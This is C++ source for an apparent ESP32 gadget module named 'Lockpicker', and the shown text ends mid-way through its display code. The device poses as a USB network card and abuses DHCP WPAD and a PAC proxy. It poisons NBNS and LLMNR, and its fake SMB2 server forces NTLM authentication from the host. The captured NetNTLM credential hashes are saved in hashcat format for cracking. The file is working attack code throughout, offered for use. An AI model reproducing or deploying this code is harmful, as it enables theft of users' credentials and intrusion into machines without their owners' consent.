#pragma once
// Lockpicker - NTLM-over-USB. Presents the device to the host as a USB NCM
// network card (src/core/usb_ncm.*), hands the host a DHCP lease whose WPAD
// option 252 points at http://192.168.7.1/wpad.dat, serves a PAC that routes the
// host's browser traffic through a proxy on :80, and makes that proxy demand
// NTLM auth (407 Proxy-Authenticate: NTLM -> Type2 challenge -> capture Type3).
// The NetNTLMv2 response is written to /evil/lockpicker/ntlm.txt in hashcat
// format, where the "Crack NTLMv2" module already reads it.
//
// On top of the WPAD/HTTP path this also runs the classic Responder surface so a
// modern host authenticates even without a browser proxy fetch:
//   - NBNS (UDP 137, broadcast) and LLMNR (UDP 5355, multicast 224.0.0.252) both
//     answer every name query with the gadget IP (192.168.7.1), poisoning name
//     resolution so the host connects to us.
//   - a minimal SMB2 server (TCP 445) completes NEGOTIATE + SESSION_SETUP: it
//     hands the client an NTLMSSP Type2 challenge wrapped in SPNEGO, then parses
//     the Type3 SESSION_SETUP and captures the NetNTLMv2 (same ntlm.txt). This is
//     the path a Windows 10/11 host takes when it tries an SMB connection to the
//     spoofed name (Explorer, mapped drive, icon fetch, etc.).
// LLMNR reception is best-effort: the NCM netif is not IGMP-joined, so a host
// that only uses LLMNR (not NBNS) may not be poisoned; NBNS stays the reliable
// trigger and SMB is the reliable capture.
//
// This is the V1 lockpicker port, re-enabled: the TinyUSB net class is compiled
// and wired in the m5stack:esp32 3.3.10 core (see usb_ncm.h for the finding), so
// no vendoring / no CFG_TUD_ECM_RNDIS build flag is needed. The gadget comes up
// at enter() via USB.begin(), exactly like "SD on USB". The NTLM Type2/Type3
// machinery is the proven code from the WiFi WPAD Abuse module, here fed by the
// USB link instead of a rogue AP.
//
// ORDERING: the USB interface must be added before the session's first
// USB.begin(). If a USB-HID module (BadUSB/Jiggler) or SD-on-USB already started
// USB this boot, enter() from a fresh boot. If the board has no USB-OTG, or USB
// was already begun, the module says so instead of pretending to run.
#include <Arduino.h>
#include <WiFi.h>            // WiFiServer/WiFiClient/WiFiUDP = lwIP TCP/UDP; no radio needed
#include <WiFiUdp.h>
#include <vector>
#include <mbedtls/base64.h>
#include "../../core/module.h"
#include "../../core/theme.h"
#include "../../core/storage.h"
#include "../../core/usb_ncm.h"
#include "../../core/layout.h"  // responsive lay:: helpers (byte-for-byte on the Cardputer)

namespace evil {

class LockpickerModule : public Module {
 public:
  const char* name() const override { return "Lockpicker"; }
  uint32_t    caps() const override { return CAP_USB_HOST | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 10; }

  bool enter(Context& ctx) override {
    ctx.display.beginBuffer(8);   // flicker-free, V1 M5Canvas 8bpp; direct fallback if low heap
    gadget_ = usbncm::begin(ip(192,168,7,1), ip(255,255,255,0), /*makeDefault=*/true);
    if (!gadget_) { drawUnavailable(ctx.display); return true; }
    // WPAD via DHCP option 252 + router/DNS = us; single victim at .2.
    usbncm::dhcpStart(ip(192,168,7,2), ip(192,168,7,1), "http://192.168.7.1/wpad.dat");
    http_.begin();
    nbns_.begin(137);
    llmnr_.beginMulticast(IPAddress(224,0,0,252), 5355);   // best-effort (no IGMP on the NCM netif)
    smb_.begin();                                          // SMB2 capture server (TCP 445)
    for (auto& sl : smbSlots_) { sl.used = false; }
    storage().mkdirs("/evil/lockpicker");
    hashCount_ = httpHits_ = n407_ = smbCaptures_ = 0;
    lastUser_ = lastDomain_ = lastClient_ = lastMach_ = "";
    capHead_ = capCount_ = 0; capAt_ = 0;
    lastDraw_ = 0;
    draw(ctx.display);
    return true;
  }

  Tick loop(Context& ctx) override {
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    if (!gadget_) return Tick::CONTINUE;
    WiFiClient c = http_.available();
    if (c) handleClient(c);
    pollNbns();
    pollLlmnr();
    pollSmb();
    uint32_t now = millis();
    bool warn = (capAt_ && now - capAt_ < 4500);                 // V1: faster refresh while WARN flashing
    if (now - lastDraw_ > (warn ? 110 : 350)) { draw(ctx.display); lastDraw_ = now; }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    ctx.display.endBuffer();
    if (!gadget_) return;
    http_.stop();
    nbns_.stop();
    llmnr_.stop();
    for (auto& sl : smbSlots_) { if (sl.used) sl.c.stop(); sl.used = false; }
    smb_.stop();
    usbncm::dhcpStop();
    // The NCM endpoint persists until reboot (a TinyUSB gadget cannot be fully
    // un-begun at runtime, same as SD on USB). The host loses its lease on exit.
  }

 private:
  static uint32_t ip(uint8_t a, uint8_t b, uint8_t c, uint8_t d) {
    return ((uint32_t)a << 24) | ((uint32_t)b << 16) | ((uint32_t)c << 8) | d;
  }

  // ---- base64 + NTLM message helpers (verbatim from WPAD Abuse) --------------
  String b64enc(const uint8_t* d, size_t n) {
    size_t ol = 0, os = 4 * ((n + 2) / 3) + 1; unsigned char* b = (unsigned char*)malloc(os);
    if (!b) return ""; if (mbedtls_base64_encode(b, os, &ol, d, n)) { free(b); return ""; }
    b[ol] = 0; String s((char*)b); free(b); return s;
  }
  bool b64dec(const String& s, std::vector<uint8_t>& out) {
    out.resize((s.length() * 3) / 4 + 4); size_t ol = 0;
    if (mbedtls_base64_decode(out.data(), out.size(), &ol, (const unsigned char*)s.c_str(), s.length()) || ol < 12) return false;
    out.resize(ol); return true;
  }
  int ntlmType(const String& b64) {
    std::vector<uint8_t> b; if (!b64dec(b64, b)) return -1;
    if (b.size() < 12 || memcmp(b.data(), "NTLMSSP", 7)) return -1;
    return b[8] | (b[9] << 8) | (b[10] << 16) | (b[11] << 24);
  }
  static void le16(std::vector<uint8_t>& v, uint16_t x) { v.push_back(x & 0xFF); v.push_back(x >> 8); }
  static void le32(std::vector<uint8_t>& v, uint32_t x) { for (int i = 0; i < 4; i++) v.push_back((x >> (8 * i)) & 0xFF); }
  static String toHex(const uint8_t* d, size_t n) { String s; for (size_t i = 0; i < n; i++) { char b[3]; sprintf(b, "%02x", d[i]); s += b; } return s; }

  std::vector<uint8_t> buildType2() {
    const char* TN = "EVILM5"; const char* NbDom = "EVILM5"; const char* NbComp = "EVILPROXY";
    const char* DnsDom = "lan"; const char* DnsComp = "evilm5.lan";
    auto u16 = [](std::vector<uint8_t>& v, const char* a) { while (*a) { v.push_back(*a++); v.push_back(0); } };
    auto av = [&](std::vector<uint8_t>& ti, uint16_t t, const char* a) {
      std::vector<uint8_t> val; u16(val, a); le16(ti, t); le16(ti, val.size()); ti.insert(ti.end(), val.begin(), val.end());
    };
    std::vector<uint8_t> h; h.reserve(256);
    const char sig[] = "NTLMSSP"; h.insert(h.end(), sig, sig + 7); h.push_back(0); le32(h, 2);
    size_t oTN = h.size(); le16(h, 0); le16(h, 0); le32(h, 0);
    le32(h, 0x00000001 | 0x00000004 | 0x00000200 | 0x00080000 | 0x00800000 | 0x02000000);
    // Fixed challenge (Responder style): HTTP and SMB NTLM exchanges interleave
    // across loop() iterations, and a per-call random chal_ was overwritten between
    // an SMB Type2 and its Type3 -> uncrackable hash. A constant challenge is safe.
    static const uint8_t kChal[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    for (int i = 0; i < 8; i++) { chal_[i] = kChal[i]; h.push_back(chal_[i]); }
    for (int i = 0; i < 8; i++) h.push_back(0);
    size_t oTI = h.size(); le16(h, 0); le16(h, 0); le32(h, 0);
    h.push_back(0x0A); h.push_back(0x00); le16(h, 18362); h.push_back(0); h.push_back(0); h.push_back(0); h.push_back(0x0F);
    uint32_t vs = h.size();
    std::vector<uint8_t> tn; u16(tn, TN); uint16_t tnl = tn.size(); uint32_t tno = vs; h.insert(h.end(), tn.begin(), tn.end());
    std::vector<uint8_t> ti; av(ti, 0x0002, NbDom); av(ti, 0x0001, NbComp); av(ti, 0x0004, DnsDom); av(ti, 0x0003, DnsComp); le16(ti, 0); le16(ti, 0);
    uint16_t til = ti.size(); uint32_t tio = tno + tnl; h.insert(h.end(), ti.begin(), ti.end());
    h[oTN] = tnl & 0xFF; h[oTN + 1] = tnl >> 8; h[oTN + 2] = tnl & 0xFF; h[oTN + 3] = tnl >> 8;
    h[oTN + 4] = tno; h[oTN + 5] = tno >> 8; h[oTN + 6] = tno >> 16; h[oTN + 7] = tno >> 24;
    h[oTI] = til & 0xFF; h[oTI + 1] = til >> 8; h[oTI + 2] = til & 0xFF; h[oTI + 3] = til >> 8;
    h[oTI + 4] = tio; h[oTI + 5] = tio >> 8; h[oTI + 6] = tio >> 16; h[oTI + 7] = tio >> 24;
    return h;
  }

  bool saveHash(const std::vector<uint8_t>& b, IPAddress ip_) {
    if (b.size() < 64 || b[8] != 3) return false;   // NTLMSSP message type must be 3 (V1 lpParseType3)
    auto l16 = [&](size_t o) { return (uint16_t)(b[o] | (b[o + 1] << 8)); };
    auto l32 = [&](size_t o) { return (uint32_t)(b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24)); };
    uint16_t dl = l16(28); uint32_t doff = l32(32); uint16_t ul = l16(36); uint32_t uoff = l32(40);
    uint16_t nl = l16(20); uint32_t noff = l32(24);
    // Bound the attacker-supplied field offsets before reading (V1 lpParseType3).
    if ((uint64_t)doff + dl > b.size() || (uint64_t)uoff + ul > b.size()) return false;   // uint64: attacker 32-bit off must not wrap
    if ((uint64_t)noff + nl > b.size() || nl < 24) return false;   // NT response >=24 (V1 lpParseType3 ntL<24)
    // Decode UTF-16LE user/domain keeping only printable ASCII (V1 lpUtf16: b!=0 && b<0x80).
    String dom, usr;
    for (int i = 0; i < dl; i += 2) if (b[doff + i] && b[doff + i] < 0x80) dom += (char)b[doff + i];
    for (int i = 0; i < ul; i += 2) if (b[uoff + i] && b[uoff + i] < 0x80) usr += (char)b[uoff + i];
    if (usr.length() == 0) return false;   // empty-user Type3 not saved, no counter bump (V1 lpParseType3)
    String sc = toHex(chal_, 8), line;
    if (nl == 24) {
      // NetNTLMv1 (hashcat -m 5500): user::domain:LMresp:NTresp:serverchallenge (V1 lpParseType3).
      uint16_t lmL = l16(12); uint32_t lmO = l32(16);
      String ntResp = toHex(&b[noff], 24);
      String lmResp = (lmL == 24 && (uint64_t)lmO + lmL <= b.size()) ? toHex(&b[lmO], 24) : ntResp;   // uint64: a 32-bit lmO near UINT32_MAX must not wrap past the size check (matches noff/doff/uoff above)
      line = usr + "::" + dom + ":" + lmResp + ":" + ntResp + ":" + sc;
    } else {
      // NetNTLMv2 (hashcat -m 5600): user::domain:serverchallenge:NTProof:blob.
      String nh = toHex(&b[noff], 16), blob = toHex(&b[noff + 16], nl - 16);
      line = usr + "::" + dom + ":" + sc + ":" + nh + ":" + blob;
    }
    storage().appendLine("/evil/lockpicker/ntlm.txt", line);
    lastUser_ = usr; lastDomain_ = dom; lastClient_ = ip_.toString(); hashCount_++;
    // Workstation name (NTLM Type3 field @44) = the victim "@ machine" id (V1 lpNoteCapture).
    uint16_t wl = l16(44); uint32_t woff = l32(48);
    String mach;
    if (wl && woff <= b.size() && (uint32_t)wl <= b.size() - woff)
      for (int i = 0; i < wl; i += 2) if (b[woff + i] && b[woff + i] < 0x80) mach += (char)b[woff + i];
    lastMach_ = mach.length() ? mach : String("?");
    // victim ring + WARN timestamp (V1 lpNoteCapture / lpCapLog, newest first).
    char entry[56];
    snprintf(entry, sizeof entry, "%s\\%s @ %s",
             dom.length() ? dom.c_str() : "?", usr.length() ? usr.c_str() : "?", lastMach_.c_str());
    strncpy(capLog_[capHead_], entry, sizeof capLog_[0] - 1);
    capLog_[capHead_][sizeof capLog_[0] - 1] = 0;
    capHead_ = (capHead_ + 1) % kRing;
    if (capCount_ < kRing) capCount_++;
    capAt_ = millis();
    return true;
  }

  // ---- HTTP proxy on :80 (wpad.dat + NTLM 407), verbatim V1 flow -------------
  String readLine(WiFiClient& c, uint32_t to = 3000) {
    String s; uint32_t t0 = millis();
    while (millis() - t0 < to) { while (c.available()) { char ch = c.read(); s += ch; if (ch == '\n') return s; if (s.length() >= 4096) return s; } delay(1); }   // cap: an unterminated line must not grow the String to OOM
    return s;
  }
  String readHeaders(WiFiClient& c, uint32_t to = 4000) {
    String h; uint32_t t0 = millis();
    while (millis() - t0 < to) { while (c.available()) { char ch = c.read(); h += ch; if (h.endsWith("\r\n\r\n")) return h; if (h.length() >= 8192) return h; } delay(1); }   // cap: missing blank-line terminator must not grow the String to OOM
    return h;
  }
  void send407(WiFiClient& c) {
    c.print("HTTP/1.1 407 Proxy Authentication Required\r\nProxy-Authenticate: NTLM\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");
    c.flush(); c.stop();
  }
  void send407Type2(WiFiClient& c, const String& t2) {
    c.print("HTTP/1.1 407 Proxy Authentication Required\r\nProxy-Authenticate: NTLM " + t2 +
            "\r\nProxy-Connection: Keep-Alive\r\nConnection: Keep-Alive\r\nContent-Length: 0\r\n\r\n");
    c.flush();
  }

  void handleClient(WiFiClient& c) {
    if (!c.connected()) return;
    String req = readLine(c); req.trim(); if (!req.length()) return;
    String hdr = readHeaders(c);
    httpHits_++;
    if (req.indexOf("wpad.dat") >= 0) {
      String pac = "function FindProxyForURL(url, host) {\n  return \"PROXY 192.168.7.1:80; DIRECT\";\n}\n";
      c.print("HTTP/1.1 200 OK\r\nContent-Type: application/x-ns-proxy-autoconfig\r\nContent-Length: ");
      c.print(pac.length()); c.print("\r\n\r\n"); c.print(pac); c.stop(); return;
    }
    String hl = hdr; hl.toLowerCase();
    int i = hl.indexOf("proxy-authorization: ntlm ");
    String b64; bool saw = false;
    if (i >= 0) { int e = hdr.indexOf("\r\n", i); b64 = hdr.substring(i + 26, (e > i) ? e : hdr.length()); b64.trim(); saw = true; }
    if (!saw) { n407_++; send407(c); return; }
    int mt = ntlmType(b64);
    if (mt == 1) {
      auto t2 = buildType2(); send407Type2(c, b64enc(t2.data(), t2.size())); n407_++;
      String rl = readLine(c, 4000); rl.trim(); if (!rl.length()) { c.stop(); return; }
      String h2 = readHeaders(c, 4000); String h2l = h2; h2l.toLowerCase();
      int i2 = h2l.indexOf("proxy-authorization: ntlm ");
      if (i2 >= 0) {
        int e2 = h2.indexOf("\r\n", i2); String b2 = h2.substring(i2 + 26, (e2 > i2) ? e2 : h2.length()); b2.trim();
        if (ntlmType(b2) == 3) { std::vector<uint8_t> raw; if (b64dec(b2, raw)) saveHash(raw, c.remoteIP()); }
      }
      c.print("HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"); c.flush(); c.stop();
    } else if (mt == 3) {
      std::vector<uint8_t> raw; if (b64dec(b64, raw)) saveHash(raw, c.remoteIP());
      c.print("HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"); c.flush(); c.stop();
    } else { n407_++; send407(c); }
  }

  // ---- NBNS name-service responder (UDP 137): answer every query -> us -------
  void pollNbns() {
    int sz = nbns_.parsePacket();
    if (sz < 12 || sz > 100) { if (sz > 0) nbns_.flush(); return; }
    uint8_t q[100]; int n = nbns_.read(q, sizeof q); if (n < 12) return;
    if (!(q[2] & 0x10) && (q[2] & 0x80) == 0) {   // standard name query (not a response)
      uint8_t r[62]; memset(r, 0, sizeof r);
      r[0] = q[0]; r[1] = q[1];                    // txid
      r[2] = 0x84; r[3] = 0x00;                    // response, authoritative (V1: R=1,AA=1,RD=0)
      // DNS/NBNS header: r[4..5]=QDCOUNT, r[6..7]=ANCOUNT. The appended RR below is the
      // ANSWER, so QDCOUNT must stay 0 and ANCOUNT=1 (V1 r[4..7]={0,0,0,1}). The old
      // r[5]=1 set QDCOUNT=1/ANCOUNT=0 -> "1 question, 0 answers" -> no IP delivered.
      r[7] = 0x01;                                 // ANCOUNT = 1
      memcpy(r + 12, q + 12, 34);                  // echo the queried name (33) + null
      int o = 12 + 34;
      r[o++] = 0x00; r[o++] = 0x20;                // type NB
      r[o++] = 0x00; r[o++] = 0x01;                // class IN
      r[o++] = 0x00; r[o++] = 0x00; r[o++] = 0x00; r[o++] = 0x3C;  // TTL 60s (V1)
      r[o++] = 0x00; r[o++] = 0x06;                // RDLENGTH
      r[o++] = 0x00; r[o++] = 0x00;                // flags
      r[o++] = 192; r[o++] = 168; r[o++] = 7; r[o++] = 1;          // our IP
      nbns_.beginPacket(nbns_.remoteIP(), nbns_.remotePort());
      nbns_.write(r, o); nbns_.endPacket();
    }
  }

  // ---- LLMNR responder (UDP 5355 multicast): answer A/AAAA -> us -------------
  // Faithful port of V1 lockpicker lpResponderPoll() LLMNR branch. selfIP is the
  // gadget IP. Reception is best-effort (the NCM netif is not IGMP-joined).
  void pollLlmnr() {
    int sz = llmnr_.parsePacket();
    if (sz <= 0) return;
    uint8_t buf[300]; int len = llmnr_.read(buf, sizeof buf);
    if (len < 12) return;
    IPAddress selfIP(192,168,7,1);
    uint16_t flags   = (buf[2] << 8) | buf[3];
    uint16_t qd      = (buf[4] << 8) | buf[5];
    uint16_t an      = (buf[6] << 8) | buf[7];
    uint8_t  nameLen = buf[12];
    if (!(flags & 0x8000) && qd != 0 && an == 0 && nameLen && nameLen < 64 &&
        (13 + nameLen + 4) <= len && buf[13 + nameLen] == 0x00) {
      const uint8_t* qp = buf + 13 + nameLen + 1;
      uint16_t qt = (qp[0] << 8) | qp[1];
      uint16_t qc = (qp[2] << 8) | qp[3];
      bool isA = (qt == 0x0001);
      if ((isA || qt == 0x001C) && qc == 0x0001) {
        uint16_t qlen = 1 + nameLen + 1 + 2 + 2;
        uint8_t r[350];
        r[0]=buf[0];r[1]=buf[1]; r[2]=0x84;r[3]=0x00; r[4]=0;r[5]=1; r[6]=0;r[7]=1;
        r[8]=0;r[9]=0; r[10]=0;r[11]=0;
        memcpy(r + 12, buf + 12, qlen);
        uint16_t ao = 12 + qlen;
        r[ao]=0xC0; r[ao+1]=0x0C; r[ao+2]=qp[0]; r[ao+3]=qp[1];
        r[ao+4]=0;r[ao+5]=1; r[ao+6]=0;r[ao+7]=0; r[ao+8]=0;r[ao+9]=0x1E;
        if (isA) {
          r[ao+10]=0;r[ao+11]=4;
          r[ao+12]=selfIP[0];r[ao+13]=selfIP[1];r[ao+14]=selfIP[2];r[ao+15]=selfIP[3];
          llmnr_.beginPacket(llmnr_.remoteIP(), llmnr_.remotePort());
          llmnr_.write(r, ao + 16); llmnr_.endPacket();
        } else {
          r[ao+10]=0;r[ao+11]=0x10; memset(r + ao + 12, 0, 10);
          r[ao+22]=0xFF;r[ao+23]=0xFF;
          r[ao+24]=selfIP[0];r[ao+25]=selfIP[1];r[ao+26]=selfIP[2];r[ao+27]=selfIP[3];
          llmnr_.beginPacket(llmnr_.remoteIP(), llmnr_.remotePort());
          llmnr_.write(r, ao + 28); llmnr_.endPacket();
        }
      }
    }
  }

  // ---- SMB2 capture server (TCP 445) ----------------------------------------
  // A Windows 10/11 host connects SMB2 (\xFE SMB) to the spoofed name. We answer
  // NEGOTIATE, then SESSION_SETUP stage 1 with an NTLMSSP Type2 challenge wrapped
  // in SPNEGO, and on stage 2 parse the Type3 and capture the NetNTLMv2. Port of
  // V1 lockpicker lpHandleSMB2/lpResponderPoll; buildNTLMType2Msg is replaced by
  // this module's buildType2() (same chal_ feeds saveHash), getWindowsTimestamp
  // by winTimestamp(), and the capture reuses saveHash() (hashcat -m 5600).
  static uint64_t winTimestamp() {
    // Windows FILETIME: 100ns ticks since 1601-01-01. No RTC here; a monotonic
    // plausible value is enough for the SMB2 NEGOTIATE SystemTime field.
    return 116444736000000000ULL + (uint64_t)millis() * 10000ULL;
  }
  static void asnLen(uint8_t* b, int& n, int v) {
    if (v < 128) { b[n++] = (uint8_t)v; }
    else if (v < 256) { b[n++] = 0x81; b[n++] = (uint8_t)v; }
    else { b[n++] = 0x82; b[n++] = (uint8_t)(v >> 8); b[n++] = (uint8_t)(v & 0xff); }
  }
  // SPNEGO NegTokenResp (accept-incomplete + supportedMech NTLMSSP) around a Type2
  static int spnego(uint8_t* out, const uint8_t* ntlm, int nlen) {
    // Chained SPNEGO wrap of a Type2 (buildType2() = fixed 144 B, worst-case out
    // = 175 B). The scratch buffers below used to be 700..780 B each = ~3 KB of
    // simultaneously-live stack on the 8 KB loopTask; 256 B each holds the real
    // token with margin. Guard nlen so none can overflow even if the Type2 ever
    // grows (max use with nlen<=200 stays <=231 B); on an impossible oversize the
    // caller just emits an empty security buffer rather than smashing the stack.
    if (nlen < 0 || nlen > 200) return 0;
    uint8_t oct[256]; int on = 0; oct[on++] = 0x04; asnLen(oct, on, nlen);
    memcpy(oct + on, ntlm, nlen); on += nlen;
    uint8_t rt[256]; int rn = 0; rt[rn++] = 0xA2; asnLen(rt, rn, on);
    memcpy(rt + rn, oct, on); rn += on;
    const uint8_t mech[] = {0xA1,0x0C,0x06,0x0A,0x2B,0x06,0x01,0x04,0x01,0x82,0x37,0x02,0x02,0x0A};
    const uint8_t neg[]  = {0xA0,0x03,0x0A,0x01,0x01};
    uint8_t sb[256]; int sn = 0;
    memcpy(sb + sn, neg, sizeof neg); sn += sizeof neg;
    memcpy(sb + sn, mech, sizeof mech); sn += sizeof mech;
    memcpy(sb + sn, rt, rn); sn += rn;
    uint8_t seq[256]; int qn = 0; seq[qn++] = 0x30; asnLen(seq, qn, sn);
    memcpy(seq + qn, sb, sn); qn += sn;
    int n = 0; out[n++] = 0xA1; asnLen(out, n, qn);
    memcpy(out + n, seq, qn); n += qn;
    return n;
  }
  static void smb2Hdr(uint8_t* o, uint16_t cmd, uint32_t status, const uint8_t* mid, uint64_t sid, uint16_t cc) {
    o[0]=0xFE;o[1]='S';o[2]='M';o[3]='B'; o[4]=64;o[5]=0; o[6]=cc&0xff;o[7]=(cc>>8)&0xff;
    memcpy(o + 8, &status, 4);
    o[12]=cmd&0xff;o[13]=(cmd>>8)&0xff; o[14]=1;o[15]=0;
    o[16]=1;o[17]=0;o[18]=0;o[19]=0;                     // Flags = SERVER_TO_REDIR
    o[20]=o[21]=o[22]=o[23]=0;
    memcpy(o + 24, mid, 8);                              // MessageId (echo)
    o[32]=0xFF;o[33]=0xFE;o[34]=0;o[35]=0; o[36]=o[37]=o[38]=o[39]=0;
    memcpy(o + 40, &sid, 8);                             // SessionId
    memset(o + 48, 0, 16);
  }
  static int smb2Negotiate(uint8_t* o, const uint8_t* mid, uint16_t cc) {
    smb2Hdr(o, 0x0000, 0, mid, 0, cc); int n = 64;
    o[n++]=65;o[n++]=0;
    o[n++]=0x01;o[n++]=0x00;            // SecurityMode = SIGNING_ENABLED
    o[n++]=0x10;o[n++]=0x02;            // DialectRevision 2.1
    o[n++]=0;o[n++]=0;
    for (int i=0;i<16;i++) o[n++]=0x11; // ServerGuid
    o[n++]=1;o[n++]=0;o[n++]=0;o[n++]=0;
    o[n++]=0;o[n++]=0;o[n++]=0x10;o[n++]=0;
    o[n++]=0;o[n++]=0;o[n++]=0x10;o[n++]=0;
    o[n++]=0;o[n++]=0;o[n++]=0x10;o[n++]=0;
    uint64_t ts = winTimestamp(); memcpy(o + n, &ts, 8); n += 8;
    memset(o + n, 0, 8); n += 8;
    o[n++]=0x80;o[n++]=0;               // SecurityBufferOffset = 128
    o[n++]=0;o[n++]=0;                  // SecurityBufferLength = 0 (empty -> client drives SPNEGO)
    o[n++]=0;o[n++]=0;o[n++]=0;o[n++]=0;
    return n;
  }
  static int smb2Session1(uint8_t* o, const uint8_t* mid, uint64_t sid, uint16_t cc,
                          const uint8_t* t2, int t2len) {
    smb2Hdr(o, 0x0001, 0xC0000016, mid, sid, cc); int n = 64;   // MORE_PROCESSING_REQUIRED
    uint8_t sp[256]; int spn = spnego(sp, t2, t2len);   // SPNEGO out <=175 B; 256 bounds the loopTask stack
    o[n++]=9;o[n++]=0; o[n++]=0;o[n++]=0;
    o[n++]=72;o[n++]=0;                 // SecurityBufferOffset = 64 + 8
    o[n++]=spn&0xff;o[n++]=(spn>>8)&0xff;
    memcpy(o + n, sp, spn); n += spn;
    return n;
  }
  static int smb2Session2(uint8_t* o, const uint8_t* mid, uint64_t sid, uint16_t cc, uint32_t status) {
    smb2Hdr(o, 0x0001, status, mid, sid, cc); int n = 64;
    o[n++]=9;o[n++]=0; o[n++]=0;o[n++]=0; o[n++]=0;o[n++]=0; o[n++]=0;o[n++]=0;
    return n;
  }
  static int findNtlmssp(const uint8_t* b, int n) {
    for (int i = 0; i + 8 <= n; i++) if (memcmp(b + i, "NTLMSSP\0", 8) == 0) return i;
    return -1;
  }
  static void smb2Send(WiFiClient& cl, const uint8_t* msg, int n) {
    uint8_t pre[4] = {0, (uint8_t)((n>>16)&0xff), (uint8_t)((n>>8)&0xff), (uint8_t)(n&0xff)};  // NBSS length prefix
    cl.write(pre, 4); cl.write(msg, n);
  }
  // One slot per TCP connection. Clients (GNOME/gvfs, smbclient, Windows Explorer) open
  // several in parallel - an anonymous probe, then the authenticated one - and the old
  // single-client server never accepted the 2nd while the 1st (or a closed probe) was
  // still held, so the connection carrying the credentials got no NEGOTIATE reply.
  struct SmbSlot { WiFiClient c; bool used = false; uint32_t lastRx = 0; };
  static constexpr int SMB_SLOTS = 4;
  static constexpr uint32_t SMB_IDLE_MS = 30000;

  void handleSmb2(SmbSlot& sl, uint8_t* pkt, int len) {
    if (len < 64) return;
    uint16_t cmd = pkt[12] | (pkt[13] << 8);
    uint16_t cc  = pkt[6]  | (pkt[7]  << 8);
    const uint8_t* mid = pkt + 24;
    static uint8_t sbuf[1200];
    static const uint64_t sid = 0x0000000000334455ULL;
    if (cmd == 0x0000) {                         // NEGOTIATE
      int n = smb2Negotiate(sbuf, mid, cc); smb2Send(sl.c, sbuf, n);
    } else if (cmd == 0x0001) {                  // SESSION_SETUP
      // Decide by the NTLMSSP message type actually carried, NOT by counting setups: after
      // a refused anonymous/first attempt the client restarts with a NEW Type1 on the same
      // connection; a counter already past 1 answered it LOGON_FAILURE with no challenge,
      // so the typed credentials were never sent.
      int off = findNtlmssp(pkt, len);
      uint8_t type = (off >= 0 && off + 12 <= len) ? pkt[off + 8] : 1;   // no NTLMSSP yet = SPNEGO init
      if (type == 3) {
        std::vector<uint8_t> v(pkt + off, pkt + len);
        if (saveHash(v, sl.c.remoteIP())) smbCaptures_++;   // anonymous/empty Type3 not counted
        int n = smb2Session2(sbuf, mid, sid, cc, 0xC000006D); smb2Send(sl.c, sbuf, n);  // LOGON_FAILURE
      } else {
        std::vector<uint8_t> t2 = buildType2();  // sets chal_ (consumed by saveHash)
        int n = smb2Session1(sbuf, mid, sid, cc, t2.data(), (int)t2.size());
        smb2Send(sl.c, sbuf, n);
      }
    }
  }
  void pollSmb() {
    // accept every pending connection into a free slot
    for (;;) {
      WiFiClient nc = smb_.available();
      if (!nc) break;
      int f = -1;
      for (int i = 0; i < SMB_SLOTS; i++) if (!smbSlots_[i].used) { f = i; break; }
      if (f < 0) {                                // all busy: evict the longest-idle one
        f = 0;
        for (int i = 1; i < SMB_SLOTS; i++) if (smbSlots_[i].lastRx < smbSlots_[f].lastRx) f = i;
        smbSlots_[f].c.stop();
      }
      smbSlots_[f].c = nc; smbSlots_[f].used = true; smbSlots_[f].lastRx = millis();
      smbSlots_[f].c.setTimeout(100);
    }
    for (int i = 0; i < SMB_SLOTS; i++) {
      SmbSlot& sl = smbSlots_[i];
      if (!sl.used) continue;
      if (!sl.c.connected() || millis() - sl.lastRx > SMB_IDLE_MS) { sl.c.stop(); sl.used = false; continue; }
      if (sl.c.available() < 4) continue;
      uint8_t nbss[4];
      if (sl.c.read(nbss, 4) != 4) continue;
      sl.lastRx = millis();
      uint32_t smbLen = ((uint32_t)nbss[1] << 16) | ((uint32_t)nbss[2] << 8) | nbss[3];
      if (smbLen == 0 || smbLen >= 16384) continue;
      uint8_t* pkt = (uint8_t*)malloc(smbLen);
      if (!pkt) continue;
      uint32_t rd = 0; uint32_t t0 = millis();    // a Type3 SMB2 can be segmented
      while (rd < smbLen && millis() - t0 < 600) {
        int k = sl.c.read(pkt + rd, smbLen - rd);
        if (k > 0) { rd += (uint32_t)k; t0 = millis(); } else delay(2);
      }
      if (rd == smbLen && smbLen >= 4 && pkt[1] == 'S' && pkt[2] == 'M' && pkt[3] == 'B') {
        if (pkt[0] == 0xFE) {                     // SMB2 (Win10/11, Samba/gvfs default)
          handleSmb2(sl, pkt, smbLen);
        } else if (pkt[0] == 0xFF) {              // SMB1 negotiate offering "SMB 2.???" -> upgrade
          bool wants2 = false;
          for (uint32_t j = 0; j + 9 <= smbLen; j++)
            if (memcmp(pkt + j, "SMB 2.???", 9) == 0 || memcmp(pkt + j, "SMB 2.002", 9) == 0) { wants2 = true; break; }
          if (wants2) { uint8_t o[256]; uint8_t zmid[8] = {0}; int n = smb2Negotiate(o, zmid, 0); smb2Send(sl.c, o, n); }
        }
      }
      free(pkt);
    }
  }

  // ---- UI (faithful port of the V1 lockpicker live sprite: coords/sizes/colors/
  // wording preserved; "NCM .7.1" replaces V1 "RNDIS .7.1" because the V2 link
  // class is NCM, not RNDIS; footer hint reflects the V2 `-to-stop control). -----
  void drawChip(Display& d, int x, int w, const char* lab, uint32_t v) {
    d.drawRoundRect(x, lay::px(d, 31), w, lay::px(d, 15), lay::px(d, 3), 0x4208);
    char b[24]; snprintf(b, sizeof b, "%s %lu", lab, (unsigned long)v);
    d.setText(0x07FF, color::Black, lay::body(d)); d.text(x + lay::px(d, 4), lay::px(d, 35), b);
  }
  void draw(Display& d) {
    uint32_t now = millis();
    bool warn  = (capAt_ && now - capAt_ < 4500);   // WARN flash for 4.5 s after a capture
    bool blink = ((now / 280) & 1);
    d.clear(color::Black);
    d.fillRect(0, 0, d.width(), lay::px(d, 15), 0x5000);            // topbar (V1 maroon)
    d.setText(color::White, 0x5000, lay::body(d)); d.text(lay::px(d, 6), lay::px(d, 4), "LOCKPICKER");
    d.setText(0xC618, 0x5000, lay::body(d));       d.text(d.width() - lay::px(d, 86), lay::px(d, 4), "NCM .7.1");
